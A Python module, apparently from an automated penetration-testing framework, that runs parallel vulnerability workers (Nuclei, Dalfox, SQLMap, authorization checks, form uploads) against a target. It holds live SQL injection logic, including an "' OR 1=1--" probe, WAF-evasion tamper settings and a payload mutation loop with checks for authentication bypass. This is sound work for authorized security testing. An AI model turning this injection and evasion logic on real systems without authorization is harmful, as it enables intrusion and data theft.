"""
Parallel Worker Pool & DAG Execution Coordinator (Phases 7 & 8).

Orchestrates independent, concurrent security auditing across orthogonal workers:
1. NucleiDASTWorker: Executes 101 specialized injection templates.
2. DalfoxXSSWorker: Performs context-aware XSS fuzzing on parameterized inputs.
3. SQLMapWorker: Non-interactive batch database testing on candidate parameters.
4. BOLAWorker: Multi-role dual-context authorization testing on tenant-bound resources.
5. SurgicalFormWorker: Multipart file uploads, XXE, and surgical state transitions.
6. TacticalRAGWorker: Autonomous pentester trial-and-error loop iterating through Tri-Store mutation ladders.

Each worker:
- Borrows authenticated credentials from SessionManager.
- Draws rate limits and write concurrency locks from TargetRateLimiter.
- Emits real-time swimlane progress events to EventBus.
- Consults TriStoreRAG via `consult_offensive_rag()` when encountering WAF blocks or filter obstacles.
"""

from __future__ import annotations

import asyncio
import json
import logging
import time
import urllib.parse
import urllib.request
from typing import Any, Dict, List, Optional, Set

from core.session_manager import session_manager
from core.target_limiter import target_limiter
from server.events import event_bus
from tools.consult_rag import consult_offensive_rag

logger = logging.getLogger("ai_asset_discovery.agents.parallel_workers.worker_pool")


class ParallelWorkerPool:
    """
    Coordinates concurrent execution of specialized vulnerability workers.
    """

    def __init__(
        self,
        target_domain: str,
        target_output_dir: str,
        seed_url: str,
        proxy: Optional[str] = None,
        concurrency: int = 4,
        katana_jsonl_path: Optional[str] = None,
        user2_auth: Optional[Dict[str, str]] = None,
        technologies: Optional[List[str]] = None,
        waf_detected: bool = False,
    ):
        self.target_domain = target_domain
        self.target_output_dir = target_output_dir
        self.seed_url = seed_url
        self.proxy = proxy
        self.concurrency = concurrency
        self.katana_jsonl_path = katana_jsonl_path
        self.user2_auth = user2_auth or {}
        self.technologies = technologies or []
        self.waf_detected = waf_detected
        self.findings: List[Dict[str, Any]] = []
        self._seen_fingerprints: Set[str] = set()

        # Infer primary DBMS from technologies
        self.detected_dbms = None
        for t_name in self.technologies:
            t_low = str(t_name).lower()
            if "sqlite" in t_low:
                self.detected_dbms = "SQLite"
                break
            elif "postgres" in t_low:
                self.detected_dbms = "PostgreSQL"
                break
            elif "mysql" in t_low or "mariadb" in t_low:
                self.detected_dbms = "MySQL"
                break
            elif "mssql" in t_low or "sql server" in t_low:
                self.detected_dbms = "Microsoft SQL Server"
                break
            elif "oracle" in t_low:
                self.detected_dbms = "Oracle"
                break

    def _emit_worker_status(
        self,
        worker_id: str,
        worker_name: str,
        progress: int,
        total: int,
        current_action: str,
        findings_count: int,
    ) -> None:
        """Emits structured swimlane status for live terminal dashboard."""
        event_bus.emit(
            "worker_status",
            {
                "worker_id": worker_id,
                "worker_name": worker_name,
                "progress": progress,
                "total": total,
                "current_action": current_action,
                "findings": findings_count,
            },
            agent_name=worker_name,
        )

    def _record_finding(self, finding: Dict[str, Any], worker_name: str) -> None:
        """Deduplicates and records verified finding across workers."""
        fp = f"{finding.get('matched_at', '')}|{finding.get('template_id', '')}|{finding.get('parameter', '')}"
        if fp not in self._seen_fingerprints:
            self._seen_fingerprints.add(fp)
            finding["discovered_by_worker"] = worker_name
            self.findings.append(finding)
            event_bus.emit(
                "terminal_log",
                {"line": f"\x1b[31m[💥 {worker_name.upper()} FINDING] {finding.get('name')} | Severity: {finding.get('severity', 'HIGH')} | URL: {finding.get('matched_at')}\x1b[0m"}
            )
            # Create Burp Repeater Tab for human inspection
            try:
                from services.burp_mcp_client import burp_mcp_client
                burp_mcp_client.create_repeater_tab(
                    tab_name=f"[{worker_name[:4]}] {finding.get('name', 'Vuln')[:25]}",
                    target_url=finding.get("matched_at", self.seed_url),
                    raw_http_request=finding.get("curl_command", f"GET {finding.get('matched_at')} HTTP/1.1\r\n\r\n"),
                )
            except Exception:
                pass

    async def run_all_workers(
        self,
        discovered_endpoints: List[str],
        structured_forms: List[Dict[str, Any]],
        parameterized_endpoints: List[str],
        active_auth_headers: Dict[str, str],
        enable_nuclei: bool = True,
        enable_dalfox: bool = True,
        enable_sqlmap: bool = True,
        enable_bola: bool = True,
        enable_forms: bool = True,
        enable_rag_evasion: bool = True,
    ) -> List[Dict[str, Any]]:
        """
        Launches all enabled independent workers concurrently.
        """
        logger.info(f"[*] Launching Parallel Worker Pool across {len(discovered_endpoints)} endpoints...")
        event_bus.emit("terminal_log", {"line": f"\x1b[35m[*] [Parallel Worker Pool] Dispatching concurrent vulnerability workers (Max RPS: {int(target_limiter.current_rps)})...\x1b[0m"})

        tasks = []

        if enable_nuclei and discovered_endpoints:
            tasks.append(self._run_nuclei_worker(discovered_endpoints))

        if enable_dalfox and parameterized_endpoints:
            tasks.append(self._run_dalfox_worker(parameterized_endpoints))

        if enable_sqlmap and parameterized_endpoints:
            tasks.append(self._run_sqlmap_worker(parameterized_endpoints))

        if enable_bola and discovered_endpoints:
            tasks.append(self._run_bola_worker(discovered_endpoints))

        if enable_forms and structured_forms:
            tasks.append(self._run_forms_worker(structured_forms))

        if enable_rag_evasion and parameterized_endpoints:
            tasks.append(self._run_rag_evasion_worker(parameterized_endpoints))

        # Gather concurrently with fault tolerance
        results = await asyncio.gather(*tasks, return_exceptions=True)
        for r in results:
            if isinstance(r, Exception):
                logger.error(f"[WorkerPool] Worker exception: {r}")

        event_bus.emit("terminal_log", {"line": f"\x1b[32m[+] [Parallel Worker Pool] All workers completed! Verified findings: {len(self.findings)}\x1b[0m"})
        return self.findings

    # =========================================================================
    # WORKER 1: NUCLEI DAST WORKER
    # =========================================================================
    async def _run_nuclei_worker(self, endpoints: List[str]) -> None:
        worker_id = "nuclei_dast"
        worker_name = "Nuclei-DAST"
        self._emit_worker_status(worker_id, worker_name, 0, len(endpoints), "Starting DAST Suite", 0)

        try:
            from tools.nuclei_tools import run_nuclei_dast_suite_raw
            # Rate-limit via target rate limiter
            auth_hdrs = session_manager.get_auth_headers()
            hits = await asyncio.to_thread(
                run_nuclei_dast_suite_raw,
                target_urls=endpoints,
                katana_jsonl_path=self.katana_jsonl_path,
                root_domain=self.target_output_dir,
                headers=auth_hdrs,
                proxy=self.proxy,
                concurrency=min(10, self.concurrency),
                rate_limit=int(target_limiter.current_rps),
                timeout=max(180, min(600, len(endpoints) * 5)),
            )
            if hits:
                for h in hits:
                    self._record_finding(h, worker_name)
        except Exception as e:
            logger.debug(f"[{worker_name}] Notice: {e}")

        self._emit_worker_status(worker_id, worker_name, len(endpoints), len(endpoints), "Complete", len(self.findings))

    # =========================================================================
    # WORKER 2: DALFOX XSS WORKER
    # =========================================================================
    async def _run_dalfox_worker(self, parameterized_urls: List[str]) -> None:
        worker_id = "dalfox_xss"
        worker_name = "Dalfox-XSS"
        self._emit_worker_status(worker_id, worker_name, 0, len(parameterized_urls), "Fuzzing XSS parameters", 0)

        try:
            from tools.dalfox_tools import run_dalfox_xss_scan
            auth_hdrs = session_manager.get_auth_headers()
            hits = await asyncio.to_thread(
                run_dalfox_xss_scan,
                target_urls=parameterized_urls[:40],
                headers=auth_hdrs,
                timeout=120,
                allowed_host=self.target_domain,
                proxy=self.proxy,
            )
            if hits:
                for h in hits:
                    self._record_finding(h, worker_name)
        except Exception as e:
            logger.debug(f"[{worker_name}] Notice: {e}")

        self._emit_worker_status(worker_id, worker_name, len(parameterized_urls), len(parameterized_urls), "Complete", len(self.findings))

    # =========================================================================
    # WORKER 3: SQLMAP WORKER
    # =========================================================================
    async def _run_sqlmap_worker(self, parameterized_urls: List[str]) -> None:
        worker_id = "sqlmap"
        worker_name = "SQLMap"
        self._emit_worker_status(worker_id, worker_name, 0, len(parameterized_urls), "Testing SQLi vectors", 0)

        try:
            from tools.sqlmap_tools import run_sqlmap_smart_verification
            auth_hdrs = session_manager.get_auth_headers()
            adaptive_tamper = "space2comment,between" if self.waf_detected else None

            hits = await asyncio.to_thread(
                run_sqlmap_smart_verification,
                target_urls=parameterized_urls[:20],
                headers=auth_hdrs,
                timeout=120,
                max_targets=20,
                allowed_host=self.target_domain,
                tamper=adaptive_tamper,
                dbms=self.detected_dbms,
                proxy=self.proxy,
            )
            if hits:
                for h in hits:
                    self._record_finding(h, worker_name)
        except Exception as e:
            logger.debug(f"[{worker_name}] Notice: {e}")

        self._emit_worker_status(worker_id, worker_name, len(parameterized_urls), len(parameterized_urls), "Complete", len(self.findings))

    # =========================================================================
    # WORKER 4: BOLA / BFLA ACCESS CONTROL WORKER
    # =========================================================================
    async def _run_bola_worker(self, endpoints: List[str]) -> None:
        worker_id = "bola_engine"
        worker_name = "BOLA-Auth"
        self._emit_worker_status(worker_id, worker_name, 0, len(endpoints), "Auditing tenant boundaries", 0)

        try:
            from core.bola_engine import DualRoleAuthEngine
            auth_hdrs = session_manager.get_auth_headers()
            engine = DualRoleAuthEngine(
                base_url=self.seed_url,
                user1_auth=auth_hdrs,
                user2_auth=self.user2_auth,
            )
            hits = await asyncio.to_thread(engine.audit_endpoints, endpoints, auto_provision=True)
            if hits:
                for h in hits:
                    self._record_finding(h, worker_name)
        except Exception as e:
            logger.debug(f"[{worker_name}] Notice: {e}")

        self._emit_worker_status(worker_id, worker_name, len(endpoints), len(endpoints), "Complete", len(self.findings))

    # =========================================================================
    # WORKER 5: SURGICAL FORM & FILE UPLOAD WORKER
    # =========================================================================
    async def _run_forms_worker(self, forms: List[Dict[str, Any]]) -> None:
        worker_id = "surgical_forms"
        worker_name = "Form-Upload"
        self._emit_worker_status(worker_id, worker_name, 0, len(forms), "Testing form mutations", 0)

        try:
            from services.burp_mcp_client import burp_mcp_client
            for i, s_form in enumerate(forms):
                f_url = s_form.get("url") or s_form.get("base_url") or f"form_{i+1}"
                self._emit_worker_status(worker_id, worker_name, i + 1, len(forms), f"Auditing {f_url[:35]}", len(self.findings))
                # Bound write operations to protect embedded databases from SQLITE_BUSY
                await target_limiter.acquire_write()
                try:
                    auth_hdrs = session_manager.get_auth_headers()
                    res = await asyncio.to_thread(burp_mcp_client.audit_structured_form, s_form, default_headers=auth_hdrs)
                    if res:
                        for h in res:
                            self._record_finding(h, worker_name)
                finally:
                    target_limiter.release_write()
        except Exception as e:
            logger.debug(f"[{worker_name}] Notice: {e}")

        self._emit_worker_status(worker_id, worker_name, len(forms), len(forms), "Complete", len(self.findings))

    # =========================================================================
    # WORKER 6: TACTICAL RAG TRIAL-AND-ERROR PENTESTING WORKER (Phase 3)
    # =========================================================================
    async def _run_rag_evasion_worker(self, parameterized_urls: List[Any]) -> None:
        worker_id = "rag_evasion"
        worker_name = "RAG-Advisor"
        total_cands = min(10, len(parameterized_urls))
        self._emit_worker_status(worker_id, worker_name, 0, total_cands, "Consulting Tri-Store RAG", 0)

        target_dialect = (self.detected_dbms or "sqlite").lower()
        auth_hdrs = session_manager.get_auth_headers()

        # Select candidate subset prioritizing high-value injection paths (search, login, query)
        def _candidate_rank(cand: Any) -> int:
            u_str = (cand.get("url", "") if isinstance(cand, dict) else str(cand)).lower()
            if any(k in u_str for k in ("search", "login", "query", "find", "filter", "product")):
                return 0
            return 1

        sorted_cands = sorted(parameterized_urls, key=_candidate_rank)
        candidate_subset = sorted_cands[:total_cands]

        for idx, cand in enumerate(candidate_subset):
            is_dict = isinstance(cand, dict)
            target_url = cand.get("url", "") if is_dict else str(cand)
            method = (cand.get("method", "GET") if is_dict else "GET").upper()
            post_data = (cand.get("data") or cand.get("body") or cand.get("post_data") or cand.get("json")) if is_dict else None

            self._emit_worker_status(worker_id, worker_name, idx + 1, len(candidate_subset), f"RAG loop on {target_url[:35]}", len(self.findings))

            try:
                parsed = urllib.parse.urlparse(target_url)
                param_name = ""
                is_json_post = method in ("POST", "PUT", "PATCH") and isinstance(post_data, dict)

                if is_json_post:
                    # Select injection parameter in JSON body (e.g. email, user, username, q)
                    p_keys = list(post_data.keys())
                    param_name = next((k for k in p_keys if any(ik in k.lower() for ik in ("email", "user", "name", "q", "query", "search"))), p_keys[0] if p_keys else "")
                else:
                    qs = urllib.parse.parse_qs(parsed.query)
                    if not qs:
                        continue
                    param_name = list(qs.keys())[0]

                if not param_name:
                    continue

                # Step 1: Send baseline canary probe to detect filter/WAF response envelope
                baseline_payload = "' OR 1=1--"
                baseline_code = 0
                baseline_body = ""
                baseline_item_count = 0

                await target_limiter.acquire_read()
                try:
                    if is_json_post:
                        base_json = dict(post_data)
                        base_json[param_name] = "test_baseline_probe"
                        req_data = json.dumps(base_json).encode("utf-8")
                        req = urllib.request.Request(
                            target_url,
                            data=req_data,
                            headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", **auth_hdrs},
                            method=method,
                        )
                    else:
                        base_qs = dict(urllib.parse.parse_qs(parsed.query))
                        base_qs[param_name] = ["test_baseline_probe"]
                        probe_q = urllib.parse.urlencode(base_qs, doseq=True)
                        b_url = urllib.parse.urlunparse(parsed._replace(query=probe_q))
                        req = urllib.request.Request(b_url, headers={"User-Agent": "Mozilla/5.0", **auth_hdrs})

                    try:
                        with urllib.request.urlopen(req, timeout=5) as r:
                            baseline_code = r.getcode()
                            baseline_body = r.read().decode("utf-8", errors="ignore")
                    except urllib.error.HTTPError as he:
                        baseline_code = he.code
                        baseline_body = he.read().decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                finally:
                    target_limiter.release_read()

                try:
                    b_json = json.loads(baseline_body)
                    if isinstance(b_json.get("data"), list):
                        baseline_item_count = len(b_json["data"])
                except Exception:
                    pass

                # Step 2: Consult Tri-Store RAG for dialect-tailored mutation ladder
                advisory = consult_offensive_rag(
                    vuln_class="sqli",
                    target_technology=target_dialect,
                    blocked_payload=baseline_payload,
                    server_response_status=baseline_code,
                    server_response_snippet=baseline_body[:200],
                    current_parameter=param_name,
                )

                mutations = advisory.get("mutation_ladder", [])
                event_bus.emit(
                    "terminal_log",
                    {"line": f"\x1b[36m[*] [RAG Advisor] Target: {target_url[:40]} | Param: '{param_name}' | Testing {len(mutations)} progressive mutations...\x1b[0m"}
                )

                # Step 3: Iterate through progressive mutation ladder (Tiers 1-5)
                for m_tier in mutations:
                    m_payload = m_tier.get("payload", "")
                    tier_name = m_tier.get("tier", "Mutation")
                    if not m_payload:
                        continue

                    m_code = 0
                    m_body = ""

                    await target_limiter.acquire_read()
                    try:
                        if is_json_post:
                            test_json = dict(post_data)
                            test_json[param_name] = m_payload
                            test_data = json.dumps(test_json).encode("utf-8")
                            m_req = urllib.request.Request(
                                target_url,
                                data=test_data,
                                headers={"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", **auth_hdrs},
                                method=method,
                            )
                        else:
                            test_qs = dict(urllib.parse.parse_qs(parsed.query))
                            test_qs[param_name] = [m_payload]
                            m_query = urllib.parse.urlencode(test_qs, doseq=True)
                            m_probe_url = urllib.parse.urlunparse(parsed._replace(query=m_query))
                            m_req = urllib.request.Request(m_probe_url, headers={"User-Agent": "Mozilla/5.0", **auth_hdrs})

                        try:
                            with urllib.request.urlopen(m_req, timeout=5) as mr:
                                m_code = mr.getcode()
                                m_body = mr.read().decode("utf-8", errors="ignore")
                        except urllib.error.HTTPError as mhe:
                            m_code = mhe.code
                            m_body = mhe.read().decode("utf-8", errors="ignore")
                        except Exception:
                            continue
                    finally:
                        target_limiter.release_read()

                    # Verification Oracles:
                    # 1. Differential Oracle: record count expansion from baseline
                    m_item_count = 0
                    try:
                        m_parsed = json.loads(m_body)
                        if isinstance(m_parsed.get("data"), list):
                            m_item_count = len(m_parsed["data"])
                    except Exception:
                        pass

                    has_expanded = m_code == 200 and (m_item_count > baseline_item_count + 5)
                    # 2. Authentication Bypass Oracle: token or session issued on login endpoint
                    has_auth_bypass = is_json_post and m_code == 200 and any(k in m_body.lower() for k in ("token", "authentication", "jwt", "umail", "bid"))
                    # 3. Database Syntax Error Oracle: explicit DB error reveals injection sink
                    has_db_error = any(err in m_body.lower() for err in ("sqlite", "syntax error", "sql error", "unrecognized token", "sequelize"))
                    # 4. Status Shift Oracle: 403 WAF block bypassed to 200 OK
                    has_waf_bypass = baseline_code == 403 and m_code == 200

                    if has_expanded or has_auth_bypass or has_db_error or has_waf_bypass:
                        vuln_title = "SQL Injection (Authentication Bypass)" if has_auth_bypass else f"SQL Injection via RAG Parser Differential ({tier_name})"
                        finding_obj = {
                            "name": vuln_title,
                            "vulnerability_type": "sql_injection",
                            "severity": "CRITICAL",
                            "matched_at": target_url,
                            "parameter": param_name,
                            "payload": m_payload,
                            "evidence": f"Triggered injection oracle (expanded items: {baseline_item_count} -> {m_item_count}, HTTP {baseline_code} -> {m_code}). Payload: '{m_payload}'",
                            "description": f"Verified SQL injection on '{param_name}' using Tri-Store RAG progressive mutation. Payload successfully demonstrated execution differential against target backend.",
                            "template_id": "rag_sqli_differential",
                            "curl_command": f"curl -i -s -X {method} '{target_url}' {'--data ' + json.dumps({param_name: m_payload}) if is_json_post else ''}",
                        }
                        self._record_finding(finding_obj, worker_name)
                        break  # Parameter proven vulnerable, proceed to next candidate

            except Exception as rag_worker_err:
                logger.debug(f"[RAG Advisor] Error processing {target_url}: {rag_worker_err}")

        self._emit_worker_status(worker_id, worker_name, len(candidate_subset), len(candidate_subset), "Complete", len(self.findings))
